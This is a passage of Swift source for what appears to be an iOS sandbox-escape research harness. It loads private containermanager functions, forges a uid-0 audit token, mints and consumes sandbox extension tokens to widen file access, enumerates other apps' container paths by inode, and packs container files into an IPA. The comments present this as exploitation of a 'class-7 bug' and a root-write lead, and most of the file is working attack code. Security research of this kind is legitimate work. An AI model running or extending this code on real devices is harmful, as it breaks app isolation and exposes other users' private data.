            body += "  files=\(files.count)\n"

            do {
                let zw = try ZipLite(url: ipaURL)
                var total = 0, skipped = 0
                for rel in files {
                    guard let data = try? Data(contentsOf: URL(fileURLWithPath: via + "/" + rel)) else {
                        skipped += 1; continue
                    }
                    try zw.add(name: "Payload/\(appDir)/\(rel)", data: data)
                    total += data.count
                }
                try zw.finish()
                let attrs = try? fm.attributesOfItem(atPath: ipaURL.path)
                let sz = (attrs?[.size] as? Int) ?? 0
                body += "  WROTE \(ipaURL.path)  file=\(sz) B  payload=\(total) B  skipped=\(skipped)\n"
            } catch {
                body += "  zip failed: \(error)\n"
            }
            return body
        }
        out += result != nil ? "  token ok\n" : "  \(err)\n"
        out += result ?? ""
        return out
    }

    /// Minimal stored-method (no compression) zip writer. iOS ships no public
    /// archive API, so the IPA is built by hand: local headers + payloads, then
    /// the central directory and EOCD. Method 0 keeps it valid and simple; the
    /// payload bytes are copied verbatim.
    final class ZipLite {
        private let fh: FileHandle
        private var entries: [(name: String, crc: UInt32, size: UInt32, offset: UInt32)] = []
        private var offset: UInt32 = 0

        private static let table: [UInt32] = {
            var t = [UInt32](repeating: 0, count: 256)
            for i in 0..<256 {
                var c = UInt32(i)
                for _ in 0..<8 { c = (c & 1) != 0 ? (0xEDB88320 ^ (c >> 1)) : (c >> 1) }
                t[i] = c
            }
            return t
        }()

        private static func crc32(_ d: Data) -> UInt32 {
            var c: UInt32 = 0xFFFFFFFF
            for b in d { c = table[Int((c ^ UInt32(b)) & 0xFF)] ^ (c >> 8) }
            return c ^ 0xFFFFFFFF
        }

        private func le16(_ v: UInt16) -> Data { Data([UInt8(v & 0xFF), UInt8((v >> 8) & 0xFF)]) }
        private func le32(_ v: UInt32) -> Data {
            Data([UInt8(v & 0xFF), UInt8((v >> 8) & 0xFF), UInt8((v >> 16) & 0xFF), UInt8((v >> 24) & 0xFF)])
        }

        init(url: URL) throws {
            FileManager.default.createFile(atPath: url.path, contents: nil)
            fh = try FileHandle(forWritingTo: url)
        }

        func add(name: String, data: Data) throws {
            let nb = Array(name.utf8)
            let crc = ZipLite.crc32(data)
            let size = UInt32(data.count)
            var h = Data()
            h.append(le32(0x04034b50)); h.append(le16(20)); h.append(le16(0x0800))
            h.append(le16(0)); h.append(le16(0)); h.append(le16(0x21))
            h.append(le32(crc)); h.append(le32(size)); h.append(le32(size))
            h.append(le16(UInt16(nb.count))); h.append(le16(0))
            h.append(contentsOf: nb)
            try fh.write(contentsOf: h)
            try fh.write(contentsOf: data)
            entries.append((name, crc, size, offset))
            offset += UInt32(h.count) + size
        }

        func finish() throws {
            let cdStart = offset
            var cd = Data()
            for e in entries {
                let nb = Array(e.name.utf8)
                cd.append(le32(0x02014b50)); cd.append(le16(20)); cd.append(le16(20)); cd.append(le16(0x0800))
                cd.append(le16(0)); cd.append(le16(0)); cd.append(le16(0x21))
                cd.append(le32(e.crc)); cd.append(le32(e.size)); cd.append(le32(e.size))
                cd.append(le16(UInt16(nb.count))); cd.append(le16(0)); cd.append(le16(0))
                cd.append(le16(0)); cd.append(le16(0)); cd.append(le32(0)); cd.append(le32(e.offset))
                cd.append(contentsOf: nb)
            }
            try fh.write(contentsOf: cd)
            var eocd = Data()
            eocd.append(le32(0x06054b50)); eocd.append(le16(0)); eocd.append(le16(0))
            eocd.append(le16(UInt16(entries.count))); eocd.append(le16(UInt16(entries.count)))
            eocd.append(le32(UInt32(cd.count))); eocd.append(le32(cdStart)); eocd.append(le16(0))
            try fh.write(contentsOf: eocd)
            try fh.close()
        }
    }

    // MARK: - mutating verbs (the root-write lead)
    //
    // The class-7 bug we proved is a *query* that only mints a token. The same
    // containment-check family gates the *mutating* MCM verbs, and those run in
    // containermanagerd (root). `container_create_or_lookup_path` is the one
    // verb that takes a *caller-supplied path*; `container_delete` /
    // `container_replace` then act on the container object it returns. If the
    // daemon accepts the path without resolving it against the container root,
    // a later replace/delete is a root operation at that path.
    //
    // The probe looks up by default (createIfNecessary=0), so it is
    // non-destructive. `create=1` is opt-in and belongs on a scratch path.

    private typealias FnManager        = @convention(c) () -> UnsafeMutableRawPointer?
    private typealias FnClientCreate   = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?,
                                                         UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    // The prototype recovered from the 24A446 wrapper chain
    // (`_container_create_or_lookup_path` -> `_…_for_current_user` ->
    // `_…_for_platform` -> `__container_legacy_lookup`): there is **no path
    // argument**. `__container_legacy_lookup` logs
    //   "class = %llu, identifier = %{private}s, group_identifier = %{private}s,
    //    create = %d, temp = %d, euid = %u, uid = %u"
    // and the wrapper maps x1->class, x2->identifier, x3->create, x4->temp,
    // x5->client, x6->error. x0 is consumed by the async perform helper.
    private typealias FnCreateOrLookup = @convention(c) (UnsafeMutableRawPointer?, UInt64,
                                                         UnsafePointer<CChar>?,
                                                         UInt8, UInt8,
                                                         UnsafeMutableRawPointer?,
                                                         UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    private typealias FnPtoPath        = @convention(c) (UnsafeMutableRawPointer?) -> UnsafePointer<CChar>?
    private typealias FnPtoU64         = @convention(c) (UnsafeMutableRawPointer?) -> UInt64
    private typealias FnDelete         = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Int32

    private static func runMutate(_ args: [String]) -> String {
        var containerClass: UInt64 = 7
        var identifier = "com.sptm-lab.SPBYHelper2"
        var path = NSHomeDirectory() + "/Documents"
        var createIfNecessary: UInt8 = 0
        var deep = false
        var mintToken = false
        // `cand` picks which candidates run; the foreign-path object is the one
        // that crashed `container_object_get_path`, so it stays opt-in and is
        // never in the default run. `what` picks the accessor suite; each
        // accessor is one call because a crash loses the whole reply.
        var cand = "control"
        var what = "class,ident,uuid"
        var forgeUID = false
        for a in args {
            if a.hasPrefix("/") { path = a }
            else if let eq = a.firstIndex(of: "=") {
                let k = String(a[a.startIndex..<eq])
                let v = String(a[a.index(after: eq)...])
                switch k {
                case "class": containerClass = UInt64(v) ?? containerClass
                case "id": identifier = v
                case "path": path = v
                case "cand": cand = v
                case "what": what = v
                case "uid0": forgeUID = (v == "1" || v.lowercased() == "true")
                case "deep": deep = (v == "1" || v.lowercased() == "true")
                case "tok": mintToken = (v == "1" || v.lowercased() == "true")
                case "create": createIfNecessary = (v == "1" || v.lowercased() == "true") ? 1 : 0
                default: break
                }
            }
        }

        guard let mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib",
                               RTLD_NOW | RTLD_LOCAL) else {
            return "sbmcm mutate: dlopen failed errno=\(errno)\n"
        }
        defer { dlclose(mgr) }

        let managerFn = sym(mgr, "container_manager", FnManager.self)
        let clientCreateFn = sym(mgr, "container_client_create_from_audit_token", FnClientCreate.self)
        let lookupFn  = sym(mgr, "container_create_or_lookup_path", FnCreateOrLookup.self)
        let getPathFn = sym(mgr, "container_get_path", FnPtoPath.self)
        let objPathFn = sym(mgr, "container_object_get_path", FnPtoPath.self)
        let getClassFn = sym(mgr, "container_get_class", FnPtoU64.self)
        let objClassFn = sym(mgr, "container_object_get_class", FnPtoU64.self)
        let objFreeFn = sym(mgr, "container_object_free", FnVoidP.self)
        let freeFn    = sym(mgr, "container_free_object", FnVoidP.self)
        let objIdentFn = sym(mgr, "container_object_get_identifier", FnPtoPath.self)
        let objUuidFn  = sym(mgr, "container_object_get_uuid", FnPtoP.self)
        let deleteFn  = sym(mgr, "container_delete", FnDelete.self)
        let copyTokenFn = sym(mgr, "container_copy_sandbox_token", FnPtoC.self)
        let objTokenFn  = sym(mgr, "container_object_get_sandbox_token", FnPtoC.self)
        let sysh = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY)
        let consumeFn = sysh.flatMap { sym($0, "sandbox_extension_consume", FnConsume.self) }
        let releaseFn = sysh.flatMap { sym($0, "sandbox_extension_release", FnRelease.self) }

        var out = "sbmcm mutate: uid=\(getuid())\n"
        out += "  resolve: manager=\(managerFn != nil) client_create=\(clientCreateFn != nil) "
        out += "create_or_lookup_path=\(lookupFn != nil) "
        out += "get_path=\((getPathFn != nil) || (objPathFn != nil)) delete=\(deleteFn != nil) "
        out += "free=\((objFreeFn != nil) || (freeFn != nil)) "
        out += "token=\((copyTokenFn != nil) || (objTokenFn != nil)) consume=\(consumeFn != nil)\n"

        guard let lookup = lookupFn else {
            return out + "  missing container_create_or_lookup_path\n"
        }

        // A client identity is required for the mutating verbs. `container_manager()`
        // is not exported on 24A446, so build one from our own audit token
        // (task_info TASK_AUDIT_TOKEN = 15, audit_token_t = 8 x uint32).
        var client: UnsafeMutableRawPointer? = nil
        var how = "none"
        if let mf = managerFn { client = mf(); how = "container_manager()" }
        if client == nil, let cf = clientCreateFn {
            var atok = [UInt32](repeating: 0, count: 8)
            var cnt = mach_msg_type_number_t(8)
            let kr: kern_return_t = atok.withUnsafeMutableBytes { ab in
                task_info(mach_task_self_, 15,
                          ab.baseAddress!.assumingMemoryBound(to: integer_t.self), &cnt)
            }
            var cerr = [UInt8](repeating: 0, count: 64)
            if forgeUID {
                // Claim uid 0 in the identity we hand the client library. The
                // audit token is a plain 8 x uint32 struct; if the library (or
                // the daemon) trusts it instead of the kernel-supplied token on
                // the XPC message, this is a privilege-escalation primitive.
                atok[1] = 0; atok[3] = 0   // euid, ruid
            }
            let got: UnsafeMutableRawPointer? = atok.withUnsafeMutableBytes { ab in
                cerr.withUnsafeMutableBytes { eb in
                    cf(ab.baseAddress, nil, eb.baseAddress)
                }
            }
            let ccode = cerr.withUnsafeBytes { $0.load(as: Int32.self) }
            client = got
            how = "client_create_from_audit_token(kr=0x\(String(kr, radix: 16)) err=\(ccode))"
        }
        guard let client = client else { return out + "  no client identity (\(how))\n" }
        out += "  client=\(client) via \(how)\n"

        func attempt(_ label: String, _ id: String, _ create: UInt8, _ cls: UInt64, _ temp: UInt8) -> String {
            var s = "  [\(label)] class=\(cls) id=\(id) create=\(create) temp=\(temp)\n"
            let fd = open(path, O_RDONLY)
            let e = fd < 0 ? errno : 0
            if fd >= 0 { close(fd) }
            s += "     CONTROL open(\(path))=\(fd >= 0 ? "OK" : "DENIED errno=\(e)")\n"
            var errBuf = [UInt8](repeating: 0, count: 64)
            let obj: UnsafeMutableRawPointer? = id.withCString { idp in
                errBuf.withUnsafeMutableBytes { eb in
                    lookup(client, cls, idp, create, temp, client, eb.baseAddress)
                }
            }
            guard let obj = obj else {
                let words = errBuf.withUnsafeBytes { raw -> String in
                    (0..<4).map { String(format: "%08x", raw.load(fromByteOffset: $0 * 4, as: UInt32.self)) }
                        .joined(separator: " ")
                }
                return s + "     -> obj=nil err=\(words)\n"
            }
            s += "     -> obj=\(obj)\n"
            if deep {
                // Accessor-by-accessor: the foreign-path object crashed
                // `container_object_get_path`, and one crash loses the whole
                // reply, so each accessor is a separate `what=` run. The
                // control is our own container, whose object must be genuine.
                for w in what.split(separator: ",").map(String.init) {
                    switch w {
                    case "class":
                        if let cls = objClassFn ?? getClassFn {
                            s += "        class=\(cls(obj))\n"
                        }
                    case "ident":
                        if let idf = objIdentFn, let c = idf(obj) {
                            s += "        identifier=\(String(cString: c))\n"
                        } else { s += "        identifier=nil\n" }
                    case "uuid":
                        if let uf = objUuidFn { s += "        uuid=\(uf(obj))\n" }
                    case "cclass":
                        if let cf = getClassFn { s += "        c_get_class=\(cf(obj))\n" }
                    case "cpath":
                        if let cf = getPathFn, let c = cf(obj) {
                            s += "        c_get_path=\(String(cString: c))\n"
                        } else { s += "        c_get_path=nil\n" }
                    case "cident":
                        if let cf = sym(mgr, "container_get_identifier", FnPtoPath.self),
                           let c = cf(obj) {
                            s += "        c_get_identifier=\(String(cString: c))\n"
                        } else { s += "        c_get_identifier=nil\n" }
                    case "dump":
                        // Fingerprint the object: the first 0x80 bytes tell us
                        // which opaque type the lookup returned.
                        let base = UnsafeRawPointer(obj)
                        for i in stride(from: 0, to: 0x80, by: 8) {
                            let w = base.load(fromByteOffset: i, as: UInt64.self)
                            let ascii = withUnsafeBytes(of: w.littleEndian) { raw -> String in
                                String(raw.map { ($0 >= 0x20 && $0 < 0x7f) ? Character(UnicodeScalar($0)) : "." })
                            }
                            s += String(format: "        +%02x %016llx %@\n", i, w, ascii)
                        }
                    case "path":
                        if let gp = objPathFn ?? getPathFn, let c = gp(obj) {
                            s += "        path=\(String(cString: c))\n"
                        } else { s += "        path=nil\n" }
                    default: break
                    }
                }
            }
            if mintToken {
                // The class-7 bug is a query that mints a token for a
                // symlink-resolved part. If this verb mints one for the
                // caller path directly, the same consume widens our profile
                // without needing a symlink at all.
                let mint = objTokenFn ?? copyTokenFn
                if let mint = mint, let c = mint(obj) {
                    let token = String(cString: c)
                    s += "        token=\(token.prefix(40))… (len \(token.utf8.count))\n"
                    if let cons = consumeFn {
                        let handle = token.withCString { cons($0) }
                        s += "        consume handle=\(handle)\(handle >= 0 ? " GRANTED" : " errno=\(errno)")\n"
                        let fd2 = open(path, O_RDONLY)
                        let e2 = fd2 < 0 ? errno : 0
                        s += "        AFTER open(\(path))=\(fd2 >= 0 ? "OK" : "DENIED errno=\(e2)")\n"
                        if fd2 >= 0 { close(fd2) }
                        let (n2, de2) = listDir(path)
                        s += "        AFTER dir=\(n2.count) entries (err=\(de2))\n"
                        if let rl = releaseFn, handle >= 0 { _ = rl(handle) }
                    } else {
                        s += "        (no sandbox_extension_consume)\n"
                    }
                } else {
                    s += "        token=nil (daemon issued no sandbox extension)\n"
                }
            }
            let (names, de) = listDir(path)
            s += "        dir=\(names.count) entries (err=\(de))\n"
            return s
        }

        let home = NSHomeDirectory()
        let control: [(String, String, UInt8, UInt64, UInt8)] = [
            ("own-c3", identifier, 0, 3, 0),
            ("own-c2", identifier, 0, 2, 0),
        ]
        let test: [(String, String, UInt8, UInt64, UInt8)] = [
            ("user-c\(containerClass)", identifier, createIfNecessary, containerClass, 0),
        ]
        var cands: [(String, String, UInt8, UInt64, UInt8)] = []
        if cand == "control" || cand == "all" { cands += control }
        if cand == "test" || cand == "all" { cands += test }
        out += "  home=\(home)\n"
        out += "  cand=\(cand) what=\(what) deep=\(deep) id=\(identifier)\n"
        for (label, i, cr, cls, tp) in cands { out += attempt(label, i, cr, cls, tp) }
        out += "  note: lookup keyed by (class, identifier); there is no path argument\n"
        return out
    }

    // MARK: - entry point

    static func run(args: [String]) -> String {
        if args.first == "wq" { return runWorseQuery(Array(args.dropFirst())) }
        if args.first == "wqclean" { return runWQClean(Array(args.dropFirst())) }
        if args.first == "matrix" { return runMatrix(Array(args.dropFirst())) }
        if args.first == "apps" { return runApps(Array(args.dropFirst())) }
        if args.first == "appipa" { return runAppIPA(Array(args.dropFirst())) }
        if args.first == "mutate" { return runMutate(Array(args.dropFirst())) }

        var path = "/private/var/mobile/Containers/Data/Application"
        var depth = 8
        var flags: UInt64 = 0x0000008000000000
        var part: UInt64 = 3
        var doRelease = true
        var probeSweep = false
        var identifier = "systemgroup.com.apple.mobilegestaltcache"

        for a in args {
            if a == "probe" { probeSweep = true }
            else if a == "keep" { doRelease = false }
            else if a.hasPrefix("/") { path = a }
            else if let eq = a.firstIndex(of: "=") {
                let k = String(a[a.startIndex..<eq])
                let v = String(a[a.index(after: eq)...])
                switch k {
                case "depth": depth = Int(v) ?? depth
                case "flags": flags = UInt64(v, radix: 16) ?? flags
                case "part": part = UInt64(v) ?? part
                case "id": identifier = v
                default: break
                }
            }
        }

        guard let (l, handles) = loadLibs() else { return "sbmcm: symbol resolution failed\n" }
        defer { for h in handles { dlclose(h) } }

        var out = "sbmcm: uid=\(getuid()) resolved(pd=\(l.setPartDomain != nil))\n"
        out += "  path=\(path)\n"
        let cfd = open(path, O_RDONLY); let ctlErr = cfd < 0 ? errno : 0; if cfd >= 0 { close(cfd) }
        out += "  CONTROL open(path)=\(cfd >= 0 ? "OK" : "DENIED errno=\(ctlErr)")\n"

        if probeSweep {
            for d in 0...12 {
                let r = attempt13(l, target: path, depth: d, part: part, flags: flags, identifier: identifier)
                out += "  probe depth=\(d) handle=\(r.handle) code=\(r.code) \(r.detail)\n"
                if r.handle >= 0, let rel = l.release { _ = rel(r.handle) }
            }
            return out
        }

        let r = attempt13(l, target: path, depth: depth, part: part, flags: flags, identifier: identifier)
        out += String(format: "  attempt class=13 part=%llu depth=%d flags=0x%llx\n", part, depth, flags)
        out += "  result: handle=\(r.handle) code=\(r.code) \(r.detail)\n"
        if r.handle >= 0 {
            out += observe(path, "AFTER")
            if doRelease, let rel = l.release { _ = rel(r.handle) }
            let afd = open(path, O_RDONLY); let aerr = afd < 0 ? errno : 0; if afd >= 0 { close(afd) }
            out += "  RELEASED recheck open(path)=\(afd >= 0 ? "OK" : "DENIED errno=\(aerr)")\n"
        }
        return out
    }
}

// fsgetpath inode enumeration: recover container directory UUIDs without any
// sandbox extension, using only the caller's own volume fsid. Paths come back
// with an optional /private prefix; normalize both sides before comparing.
enum SandboxPaths {
    private static func norm(_ s: String) -> String {
        s.hasPrefix("/private/") ? String(s.dropFirst("/private".count)) : s
    }

    static func run(args: [String]) -> String {
        var prefix = "/var/mobile/Containers/Data/Application"
        var maxIno = 200000
        for a in args {
            if a.hasPrefix("/") { prefix = a }
            else if let n = Int(a) { maxIno = n }
        }
        let seed = NSHomeDirectory()
        var sfs = statfs()
        guard statfs(seed, &sfs) == 0 else {
            return "sbmlist: statfs seed failed errno=\(errno)\n"
        }
        let npre = norm(prefix)
        var out = "sbmlist: seed=\(seed) prefix=\(prefix) maxIno=\(maxIno)\n"
        var found: [String] = []
        var buf = [CChar](repeating: 0, count: 1200)
        for ino in 1...maxIno {
            let n = buf.withUnsafeMutableBufferPointer { bp -> Int in
                withUnsafeMutablePointer(to: &sfs.f_fsid) { fsidp in
                    fsgetpath(bp.baseAddress, bp.count, fsidp, UInt64(ino))
                }
            }
            if n <= 0 { continue }
            let p = norm(String(cString: buf))
            if p.hasPrefix(npre), p.count > npre.count,
               p[p.index(p.startIndex, offsetBy: npre.count)] == "/" {
                let rest = p.dropFirst(npre.count + 1)
                if !rest.contains("/") { found.append(p) }
            }
        }
        out += "  found \(found.count) entry(ies) under prefix:\n"
        for f in found.prefix(60) { out += "    \(f)\n" }
        return out
    }
}
